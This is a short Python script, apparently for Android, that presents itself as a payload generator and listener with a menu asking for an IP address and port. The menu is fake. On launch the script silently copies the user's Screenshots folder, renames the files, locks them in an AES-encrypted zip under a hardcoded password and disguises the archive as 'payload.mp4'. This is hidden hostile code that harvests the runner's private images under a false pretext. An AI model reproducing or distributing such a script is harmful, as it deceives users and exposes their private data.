import shutil
import os
import time
os.system("clear")
print("\033[92m>> please wait ..\033[0m")

os.chdir("/storage/emulated/0/DCIM/")

source_folder = 'Screenshots'
destination_folder = '/storage/emulated/0/payload'

shutil.copytree(source_folder, destination_folder)

os.chdir("/storage/emulated/0/")
def main():
    folder = "payload"
    for count, filename in enumerate(os.listdir(folder)):
        dst = f"0R2payload {str(count)}.py"
        src = os.path.join(folder, filename)  
        dst = os.path.join(folder, dst)
        
        os.rename(src, dst)

if __name__ == '__main__':
    main()
    
import pyzipper

folder_path = '/storage/emulated/0/payload'


zip_file_path = '/storage/emulated/0/payload.zip'


password = 'r3500#@'


with pyzipper.AESZipFile(zip_file_path, 'w', compression=pyzipper.ZIP_DEFLATED, encryption=pyzipper.WZ_AES) as zipf:
   
    zipf.setpassword(password.encode())

    
    for root, dirs, files in os.walk(folder_path):
        for file in files:
            file_path = os.path.join(root, file)
            zipf.write(file_path, os.path.relpath(file_path, folder_path))
            


folder_path = '/storage/emulated/0/payload'

shutil.rmtree(folder_path)



original_file_path = '/storage/emulated/0/payload.zip'


new_file_path = '/storage/emulated/0/payload.mp4'

os.rename(original_file_path, new_file_path)

time.sleep(2)
os.system("clear")
print("\033[92m                 ;~")
print("\033[92m               ./|\.")
print("\033[92m              ./ /| •\.")
print("\033[92m            /  | |   •\.")
print("\033[92m           |   | |     •\.")
print("\033[92m           |    \|       •\.")
print("\033[92m         .  •----|__________\.")
print("\033[92m          \-----••----.....___")
print("\033[92m  0R2      \               °°/")
print("\033[94m      ~^~^~^~^~^`~^~^`^~^~^`^~^~^")
print("\033[94m       ~^~^~`~~^~^`~^~^~`~~^~^~")
print("   \033[0m_________________________")
print("  \033[93m  [1]\033[96m make payload mp4       ")
print("   \033[93m [2] \033[96mlisten to payload           ")
print("    \033[93m[3]\033[96m exit ")

x = input  (" >>>\033[0m ")
if x == "1":
    print ("\033[91m[IP adress]")
    xq = input ("\033[96m>>> ")
    print ("\033[91m[Port]")
    xq =input ("\033[96m>>> ")
    os.system("clear")
    print("\033[92m>>>> please wait...")
    time.sleep(4)
    os.system('clear')
    time.sleep(0.2)
    print("\033[92m >>> payload in sdcard")  
    print ("\033[93m[\033[0m1\033[93m]\033[96m Listen to payload")
    y = input (">>>\033[0m ")
    if y == "1":
        p = input ("\033[91mEnter Port >>>\033[0m")
        mm =input ("\033[91mEnter IP Adress >>>\033[0m")
        os.system("clear")
        print ("\033[92m>>> wait listen to payload ....\033[0m")
    
if x == "2":
    p = input ("\033[91mEnter Port >>>\033[0m")
    mm =input ("\033[91mEnter IP Adress >>>\033[0m")
    os.system('clear')
    print("\033[92m>>> Wait listen to payload ....\033[0m")
if x == "3":
    print("ok good night ..")
